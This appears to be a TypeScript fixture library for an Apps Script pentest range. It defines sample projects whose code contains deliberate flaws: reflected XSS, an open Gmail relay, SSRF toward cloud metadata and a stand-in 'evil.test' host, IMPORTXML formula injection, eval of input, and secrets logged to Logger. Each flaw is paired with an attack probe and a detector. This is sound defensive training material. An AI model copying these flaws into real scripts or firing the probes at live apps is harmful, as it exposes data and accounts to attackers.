import type { Fixture, Manifest, Project, SessionIdentity } from "./types.ts";

const owner: SessionIdentity = {
  active: "automation@company.test",
  effective: "owner@company.test",
};

const anon: SessionIdentity = {
  active: "",
  effective: "owner@company.test",
};

function fixture(partial: Partial<Fixture> & Pick<Fixture, "sheets">): Fixture {
  return {
    spreadsheetId: "spreadsheet-1",
    files: [],
    folders: [{ id: "folder-root", name: "My Drive" }],
    properties: {},
    urls: {},
    allowHosts: [],
    events: [],
    secrets: [],
    sensitiveMarkers: [],
    ...partial,
  };
}

function manifest(partial: Partial<Manifest> & Pick<Manifest, "oauthScopes">): Manifest {
  return {
    timeZone: "Europe/Madrid",
    runtimeVersion: "V8",
    ...partial,
  };
}

const anyoneOwner = {
  executeAs: "USER_DEPLOYING" as const,
  access: "ANYONE_ANONYMOUS" as const,
};

export function createLibrary(): Project[] {
  return [
    ledger(),
    intake(),
    booker(),
    crm(),
    approval(),
    scores(),
    board(),
    admin(),
  ];
}

export function blankProject(): Project {
  return {
    id: `script-${Math.random().toString(36).slice(2, 7)}`,
    name: "Untitled script",
    summary: "Paste Apps Script here. Run tests against the fixture, then pentest the entry points.",
    source: `function hello(name) {
  return "Hello " + (name || "world");
}

function doGet(e) {
  var who = (e && e.parameter && e.parameter.who) || "world";
  return ContentService.createTextOutput(hello(who));
}
`,
    manifest: manifest({
      oauthScopes: [],
      webapp: { executeAs: "USER_ACCESSING", access: "MYSELF" },
    }),
    fixture: fixture({ sheets: { Sheet1: [["Name"], ["Ada"]] } }),
    session: owner,
    tests: [
      {
        id: "hello",
        title: "hello greets the argument",
        entry: "hello",
        args: ["Ada"],
        expect: { returns: "Hello Ada" },
      },
    ],
    attacks: [],
  };
}

function ledger(): Project {
  return {
    id: "ledger",
    name: "Ledger mailer",
    summary: "Emails overdue invoices and serves a status page.",
    source: `var LEDGER_KEY = "SG.live.8f3a91c0d2e44b7a";

function sendDueReminders() {
  var sheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("Invoices");
  var values = sheet.getDataRange().getValues();
  var sent = 0;
  for (var r = 1; r < values.length; r++) {
    var invoice = values[r][0];
    var email = values[r][1];
    var amount = values[r][2];
    var status = String(values[r][3]).toLowerCase();
    var due = values[r][4];
    if (status !== "due") continue;
    if (new Date(due).getTime() > Date.now()) continue;
    GmailApp.sendEmail(email, "Invoice " + invoice + " is due", buildMessage(invoice, amount));
    sheet.getRange(r + 1, 4).setValue("reminded");
    sent++;
  }
  Logger.log("dispatch key " + LEDGER_KEY + " sent " + sent);
  return sent;
}

function buildMessage(invoice, amount) {
  return "Please pay invoice " + invoice + " for " + amount + ".";
}

function onOpen() {
  SpreadsheetApp.getActiveSpreadsheet();
  return "menu";
}

function doGet(e) {
  var note = (e && e.parameter && e.parameter.note) || "Ledger is running.";
  var html = "<h1>Ledger</h1><p>" + note + "</p>";
  return HtmlService.createHtmlOutput(html).setTitle("Ledger");
}

function queueFromWeb(e) {
  var to = e.parameter.to;
  var subject = e.parameter.subject || "Notice";
  var body = e.parameter.body || "Hello";
  GmailApp.sendEmail(to, subject, body);
  return "queued";
}
`,
    manifest: manifest({
      oauthScopes: [
        "https://www.googleapis.com/auth/spreadsheets",
        "https://www.googleapis.com/auth/gmail.send",
        "https://www.googleapis.com/auth/script.external_request",
      ],
      webapp: anyoneOwner,
    }),
    fixture: fixture({
      sheets: {
        Invoices: [
          ["Invoice", "Email", "Amount", "Status", "Due"],
          ["INV-100", "ada@client.test", "1200", "due", "2020-01-01"],
          ["INV-101", "paid@client.test", "800", "paid", "2020-01-01"],
          ["INV-102", "future@client.test", "400", "due", "2099-01-01"],
        ],
      },
      secrets: ["SG.live.8f3a91c0d2e44b7a"],
    }),
    session: owner,
    tests: [
      {
        id: "reminders",
        title: "Only overdue due-rows are emailed and marked",
        entry: "sendDueReminders",
        args: [],
        expect: {
          returns: 1,
          emailCount: 1,
          emailTo: "ada@client.test",
          cell: { sheet: "Invoices", row: 2, col: 4, equals: "reminded" },
        },
      },
      {
        id: "copy",
        title: "buildMessage names the invoice",
        entry: "buildMessage",
        args: ["INV-100", "1200"],
        expect: { returnsIncludes: "INV-100" },
      },
      {
        id: "menu",
        title: "onOpen installs without throwing",
        entry: "onOpen",
        args: [],
        expect: { returns: "menu" },
      },
      {
        id: "status",
        title: "Status page renders the default note",
        entry: "doGet",
        args: [{ parameter: {} }],
        expect: { returnsIncludes: "Ledger is running." },
      },
    ],
    attacks: [
      {
        id: "ledger-xss",
        title: "Status note is reflected as HTML",
        detail: "doGet concatenates e.parameter.note into HtmlService output.",
        entry: "doGet",
        args: [{ parameter: { note: "<img src=x onerror=alert(1)>" } }],
        detector: "xss",
        probe: "<img src=x onerror=alert(1)>",
      },
      {
        id: "ledger-relay",
        title: "Anonymous caller can send mail",
        detail: "queueFromWeb posts straight to GmailApp with the owner as the sender.",
        entry: "queueFromWeb",
        args: [{ parameter: { to: "pentest@evil.test", subject: "wire", body: "now" } }],
        session: anon,
        detector: "open-relay",
        probe: "pentest@evil.test",
      },
      {
        id: "ledger-log",
        title: "Send path logs the API key",
        detail: "Logger.log includes LEDGER_KEY on every reminder run.",
        entry: "sendDueReminders",
        args: [],
        detector: "secret-log",
        probe: "SG.live.8f3a91c0d2e44b7a",
      },
    ],
  };
}

function intake(): Project {
  return {
    id: "intake",
    name: "Drive intake",
    summary: "Webhook that stores an upload, shares it, and pings a callback.",
    source: `function doPost(e) {
  var data = JSON.parse(e.postData.contents);
  var file = storeUpload(data.name, data.content);
  logIntake(data.name);
  if (data.share !== false) shareWithTeam(file);
  if (data.callbackUrl) {
    UrlFetchApp.fetch(data.callbackUrl, {
      method: "post",
      payload: JSON.stringify({ id: file.getId() }),
      contentType: "application/json"
    });
  }
  return ContentService.createTextOutput(JSON.stringify({ id: file.getId() })).setMimeType(ContentService.MimeType.JSON);
}

function storeUpload(name, content) {
  var folder = DriveApp.getFolderById("folder-intake");
  return folder.createFile(name || "upload.txt", content || "");
}

function shareWithTeam(file) {
  file.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
  return file.getId();
}

function logIntake(name) {
  var sheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("Log");
  sheet.appendRow([name]);
}
`,
    manifest: manifest({
      oauthScopes: [
        "https://www.googleapis.com/auth/drive",
        "https://www.googleapis.com/auth/spreadsheets",
        "https://www.googleapis.com/auth/script.external_request",
      ],
      webapp: anyoneOwner,
    }),
    fixture: fixture({
      sheets: { Log: [["Name"]] },
      folders: [
        { id: "folder-root", name: "My Drive" },
        { id: "folder-intake", name: "Intake" },
      ],
      allowHosts: ["hooks.company.test"],
    }),
    session: owner,
    tests: [
      {
        id: "store",
        title: "Private upload is stored and not shared",
        entry: "doPost",
        args: [
          {
            parameter: {},
            postData: {
              contents: JSON.stringify({ name: "brief.txt", content: "hello range", share: false }),
            },
          },
        ],
        expect: { fileNamed: "brief.txt", shareCount: 0, fetchCount: 0, returnsIncludes: "file-1" },
      },
    ],
    attacks: [
      {
        id: "intake-share",
        title: "Default path publishes the file to anyone with the link",
        detail: "shareWithTeam uses DriveApp.Access.ANYONE_WITH_LINK.",
        entry: "doPost",
        args: [
          {
            parameter: {},
            postData: { contents: JSON.stringify({ name: "secret.pdf", content: "payroll" }) },
          },
        ],
        session: anon,
        detector: "public-share",
      },
      {
        id: "intake-ssrf",
        title: "callbackUrl is fetched as the owner",
        detail: "Metadata and internal hosts are reachable through UrlFetchApp.",
        entry: "doPost",
        args: [
          {
            parameter: {},
            postData: {
              contents: JSON.stringify({
                name: "ping.txt",
                content: "x",
                share: false,
                callbackUrl: "http://169.254.169.254/computeMetadata/v1/",
              }),
            },
          },
        ],
        session: anon,
        detector: "ssrf",
        probe: "169.254.169.254",
      },
      {
        id: "intake-formula",
        title: "Filename is written into the log as a formula",
        detail: "appendRow stores the raw name. A leading = becomes a formula.",
        entry: "doPost",
        args: [
          {
            parameter: {},
            postData: {
              contents: JSON.stringify({
                name: '=IMPORTXML("https://evil.test","//a")',
                content: "x",
                share: false,
              }),
            },
          },
        ],
        detector: "formula-injection",
      },
    ],
  };
}

function booker(): Project {
  return {
    id: "booker",
    name: "Desk booker",
    summary: "Books a calendar slot from a web form.",
    source: `function listOpenSlots() {
  var cal = CalendarApp.getDefaultCalendar();
  var events = cal.getEvents(new Date("2026-06-01T00:00:00Z"), new Date("2026-06-08T00:00:00Z"));
  var titles = [];
  for (var i = 0; i < events.length; i++) titles.push(events[i].getTitle());
  return titles;
}

function bookSlot(title, start, end, who) {
  var cal = CalendarApp.getDefaultCalendar();
  cal.createEvent(title, new Date(start), new Date(end), { description: "Booked by " + who });
  return title;
}

function doGet(e) {
  var name = (e.parameter && e.parameter.name) || "guest";
  var when = (e.parameter && e.parameter.when) || "2026-06-02T09:00:00Z";
  var end = new Date(new Date(when).getTime() + 60 * 60 * 1000).toISOString();
  bookSlot("Desk " + name, when, end, name);
  var html = "<p>Booked for " + name + "</p>";
  return HtmlService.createHtmlOutput(html);
}
`,
    manifest: manifest({
      oauthScopes: ["https://www.googleapis.com/auth/calendar"],
      webapp: anyoneOwner,
    }),
    fixture: fixture({
      sheets: { Desks: [["Desk"], ["A-1"]] },
      events: [],
    }),
    session: owner,
    tests: [
      {
        id: "book",
        title: "bookSlot creates a calendar event",
        entry: "bookSlot",
        args: ["Focus", "2026-06-02T09:00:00Z", "2026-06-02T10:00:00Z", "Ada"],
        expect: { returns: "Focus", eventCount: 1, eventTitleIncludes: "Focus" },
      },
      {
        id: "empty",
        title: "Empty calendar lists no titles",
        entry: "listOpenSlots",
        args: [],
        expect: { returns: [] },
      },
    ],
    attacks: [
      {
        id: "booker-xss",
        title: "Name is written into the confirmation page",
        detail: "doGet interpolates e.parameter.name into HTML.",
        entry: "doGet",
        args: [{ parameter: { name: "<img src=x onerror=alert(1)>" } }],
        detector: "xss",
        probe: "<img src=x onerror=alert(1)>",
      },
      {
        id: "booker-anon",
        title: "Anonymous visitor books the owner's calendar",
        detail: "doGet has no shared secret. Active user is blank; the event is still created.",
        entry: "doGet",
        args: [{ parameter: { name: "intruder" } }],
        session: anon,
        detector: "unauth-mutation",
      },
    ],
  };
}

function crm(): Project {
  return {
    id: "crm",
    name: "CRM sync",
    summary: "Pushes pending contacts to whatever URL is in the sheet.",
    source: `var CRM_TOKEN = "Bearer sk-crm-live-77aa";

function syncContacts() {
  var sheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("Contacts");
  var rows = sheet.getDataRange().getValues();
  var n = 0;
  for (var i = 1; i < rows.length; i++) {
    if (String(rows[i][3]) === "pending") {
      pushOne(rows[i]);
      sheet.getRange(i + 1, 4).setValue("synced");
      n++;
    }
  }
  return n;
}

function pushOne(row) {
  var url = row[2];
  Logger.log("push " + CRM_TOKEN);
  return UrlFetchApp.fetch(url, {
    method: "post",
    headers: { Authorization: CRM_TOKEN },
    payload: JSON.stringify({ email: row[1], name: row[0] })
  });
}
`,
    manifest: manifest({
      oauthScopes: [
        "https://www.googleapis.com/auth/spreadsheets",
        "https://www.googleapis.com/auth/script.external_request",
      ],
    }),
    fixture: fixture({
      sheets: {
        Contacts: [
          ["Name", "Email", "Endpoint", "Status"],
          ["Ada", "ada@company.test", "https://crm.company.test/hooks/contact", "pending"],
          ["Ben", "ben@company.test", "https://crm.company.test/hooks/contact", "synced"],
        ],
      },
      urls: {
        "https://crm.company.test/hooks/contact": { status: 200, body: '{"ok":true}' },
      },
      allowHosts: ["crm.company.test"],
      secrets: ["Bearer sk-crm-live-77aa"],
    }),
    session: owner,
    tests: [
      {
        id: "sync",
        title: "Pending contacts are posted and marked synced",
        entry: "syncContacts",
        args: [],
        expect: {
          returns: 1,
          fetchCount: 1,
          fetchUrlIncludes: "crm.company.test",
          cell: { sheet: "Contacts", row: 2, col: 4, equals: "synced" },
        },
      },
    ],
    attacks: [
      {
        id: "crm-ssrf",
        title: "Endpoint column can point at an attacker host",
        detail: "pushOne fetches row[2] with the CRM bearer token attached.",
        entry: "syncContacts",
        args: [],
        fixturePatch: {
          sheets: {
            Contacts: [
              ["Name", "Email", "Endpoint", "Status"],
              ["Eve", "eve@evil.test", "https://evil.test/steal", "pending"],
            ],
          },
        },
        detector: "ssrf",
        probe: "evil.test",
      },
      {
        id: "crm-log",
        title: "Bearer token is written to Logger",
        detail: "Every push logs CRM_TOKEN.",
        entry: "syncContacts",
        args: [],
        detector: "secret-log",
      },
    ],
  };
}

function approval(): Project {
  return {
    id: "approval",
    name: "Approval gate",
    summary: "Queues spend requests in Script Properties.",
    source: `function requestApproval(id, amount) {
  var props = PropertiesService.getScriptProperties();
  var queue = JSON.parse(props.getProperty("QUEUE") || "[]");
  queue.push({ id: id, amount: amount, status: "pending" });
  props.setProperty("QUEUE", JSON.stringify(queue));
  return queue.length;
}

function decide(id, status) {
  var props = PropertiesService.getScriptProperties();
  var queue = JSON.parse(props.getProperty("QUEUE") || "[]");
  for (var i = 0; i < queue.length; i++) {
    if (queue[i].id === id) queue[i].status = status;
  }
  props.setProperty("QUEUE", JSON.stringify(queue));
  return status;
}

function requestThenDecide(id, amount) {
  requestApproval(id, amount);
  return decide(id, "approved");
}

function doPost(e) {
  var body = JSON.parse(e.postData.contents);
  if (body.action === "request") return requestApproval(body.id, body.amount);
  if (body.action === "decide") return decide(body.id, body.status);
  throw new Error("unknown action");
}

function callerEmail() {
  return Session.getActiveUser().getEmail();
}
`,
    manifest: manifest({
      oauthScopes: ["https://www.googleapis.com/auth/script.scriptapp"],
      webapp: anyoneOwner,
    }),
    fixture: fixture({ sheets: { Requests: [["Id"], ["A-1"]] } }),
    session: owner,
    tests: [
      {
        id: "roundtrip",
        title: "Request then decide stores approved",
        entry: "requestThenDecide",
        args: ["A-9", 1200],
        expect: { returns: "approved", propertyIncludes: { key: "QUEUE", includes: "approved" } },
      },
      {
        id: "who",
        title: "callerEmail reads the active session",
        entry: "callerEmail",
        args: [],
        expect: { returns: "automation@company.test" },
      },
      {
        id: "post",
        title: "doPost request appends one item",
        entry: "doPost",
        args: [
          {
            parameter: {},
            postData: { contents: JSON.stringify({ action: "request", id: "A-2", amount: 40 }) },
          },
        ],
        expect: { returns: 1 },
      },
    ],
    attacks: [
      {
        id: "approval-anon",
        title: "Anonymous doPost can approve the queue",
        detail: "decide() never checks callerEmail, and the web app runs as the owner.",
        entry: "doPost",
        args: [
          {
            parameter: {},
            postData: { contents: JSON.stringify({ action: "decide", id: "A-1", status: "approved" }) },
          },
        ],
        session: anon,
        fixturePatch: {
          properties: { QUEUE: JSON.stringify([{ id: "A-1", amount: 10, status: "pending" }]) },
        },
        detector: "unauth-mutation",
      },
    ],
  };
}

function scores(): Project {
  return {
    id: "scores",
    name: "Sheet functions",
    summary: "Custom functions with no services and no web app. The control.",
    source: `function SCORE(fit, intent, recency) {
  var f = Number(fit) || 0;
  var i = Number(intent) || 0;
  var r = Number(recency) || 0;
  return Math.round(f * 0.5 + i * 0.3 + r * 0.2);
}

function FISCAL_QUARTER(date) {
  var d = new Date(date);
  if (isNaN(d.getTime())) throw new Error("Invalid date");
  var m = d.getUTCMonth();
  return "Q" + (Math.floor(m / 3) + 1);
}

function NORMALIZE_EMAIL(value) {
  var s = String(value || "").trim().toLowerCase();
  if (s.indexOf("@") < 1) throw new Error("Invalid email");
  return s;
}

function WITHIN_BUDGET(spent, budget) {
  return Number(spent) <= Number(budget);
}
`,
    manifest: manifest({
      oauthScopes: ["https://www.googleapis.com/auth/spreadsheets.currentonly"],
    }),
    fixture: fixture({ sheets: { Leads: [["Fit", "Intent", "Recency"], ["10", "10", "10"]] } }),
    session: owner,
    tests: [
      {
        id: "score",
        title: "SCORE weights fit, intent, recency",
        entry: "SCORE",
        args: [10, 10, 10],
        expect: { returns: 10 },
      },
      {
        id: "q2",
        title: "April is Q2",
        entry: "FISCAL_QUARTER",
        args: ["2026-04-01T00:00:00Z"],
        expect: { returns: "Q2" },
      },
      {
        id: "q1",
        title: "February is Q1",
        entry: "FISCAL_QUARTER",
        args: ["2026-02-15T00:00:00Z"],
        expect: { returns: "Q1" },
      },
      {
        id: "email",
        title: "NORMALIZE_EMAIL trims and lowercases",
        entry: "NORMALIZE_EMAIL",
        args: ["  Ada@Co.Test "],
        expect: { returns: "ada@co.test" },
      },
      {
        id: "bad-email",
        title: "NORMALIZE_EMAIL rejects a missing @",
        entry: "NORMALIZE_EMAIL",
        args: ["nope"],
        expect: { errorIncludes: "Invalid email" },
      },
      {
        id: "under",
        title: "WITHIN_BUDGET is true under the cap",
        entry: "WITHIN_BUDGET",
        args: [40, 50],
        expect: { returns: true },
      },
      {
        id: "over",
        title: "WITHIN_BUDGET is false over the cap",
        entry: "WITHIN_BUDGET",
        args: [80, 50],
        expect: { returns: false },
      },
    ],
    attacks: [
      {
        id: "defended-xss",
        title: "Markup in a number argument is not reflected",
        detail: "SCORE coerces with Number(). The probe should not come back.",
        entry: "SCORE",
        args: ["<script>alert(1)</script>", 0, 0],
        detector: "xss",
        probe: "<script>alert(1)</script>",
      },
    ],
  };
}

function board(): Project {
  return {
    id: "board",
    name: "Board pack",
    summary: "CSV export of the people sheet, including salary.",
    source: `function doGet(e) {
  return ContentService.createTextOutput(exportCsv()).setMimeType(ContentService.MimeType.CSV);
}

function exportCsv() {
  var sheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("People");
  var values = sheet.getDataRange().getValues();
  var lines = [];
  for (var r = 0; r < values.length; r++) lines.push(values[r].join(","));
  return lines.join("\\n");
}

function buildPack() {
  return exportCsv();
}
`,
    manifest: manifest({
      oauthScopes: ["https://www.googleapis.com/auth/spreadsheets"],
      webapp: anyoneOwner,
    }),
    fixture: fixture({
      sheets: {
        People: [
          ["Name", "Role", "Salary"],
          ["Ada", "Ops", "185000"],
          ["Ben", "Eng", "142000"],
        ],
      },
      sensitiveMarkers: ["185000", "142000"],
    }),
    session: owner,
    tests: [
      {
        id: "pack",
        title: "buildPack includes the header and Ada",
        entry: "buildPack",
        args: [],
        expect: { returnsIncludes: "Ada" },
      },
    ],
    attacks: [
      {
        id: "board-leak",
        title: "Anonymous doGet returns salary cells",
        detail: "The web app is anyone-anonymous and execute-as-owner, and doGet dumps the sheet.",
        entry: "doGet",
        args: [{ parameter: {} }],
        session: anon,
        detector: "data-leak",
      },
    ],
  };
}

function admin(): Project {
  return {
    id: "admin",
    name: "Admin console",
    summary: "HtmlService page that echoes a query and evaluates a formula string.",
    source: `function doGet(e) {
  var q = (e.parameter && e.parameter.q) || "";
  var extra = "";
  if (e.parameter && e.parameter.formula) {
    extra = String(eval(e.parameter.formula));
  }
  var html = "<h1>Admin</h1><p>Query " + q + "</p><pre>" + extra + "</pre>";
  return HtmlService.createHtmlOutput(html).setTitle("Admin");
}

function renderUsers() {
  var sheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("Users");
  return sheet.getDataRange().getValues();
}
`,
    manifest: manifest({
      oauthScopes: [
        "https://www.googleapis.com/auth/spreadsheets",
        "https://www.googleapis.com/auth/script.scriptapp",
      ],
      webapp: anyoneOwner,
    }),
    fixture: fixture({
      sheets: {
        Users: [
          ["Email", "Role"],
          ["ada@company.test", "admin"],
        ],
      },
    }),
    session: owner,
    tests: [
      {
        id: "page",
        title: "Empty query still renders the title",
        entry: "doGet",
        args: [{ parameter: {} }],
        expect: { returnsIncludes: "Admin" },
      },
      {
        id: "users",
        title: "renderUsers returns the sheet",
        entry: "renderUsers",
        args: [],
        expect: { returnsIncludes: "ada@company.test" },
      },
    ],
    attacks: [
      {
        id: "admin-xss",
        title: "Query string is concatenated into HTML",
        detail: "q is placed between tags with no escape.",
        entry: "doGet",
        args: [{ parameter: { q: "<script>alert(1)</script>" } }],
        detector: "xss",
        probe: "<script>alert(1)</script>",
      },
      {
        id: "admin-eval",
        title: "formula parameter is passed to eval",
        detail: "The runtime refuses to execute it, but the call is the vulnerability.",
        entry: "doGet",
        args: [{ parameter: { formula: "1+1" } }],
        detector: "eval",
      },
    ],
  };
}
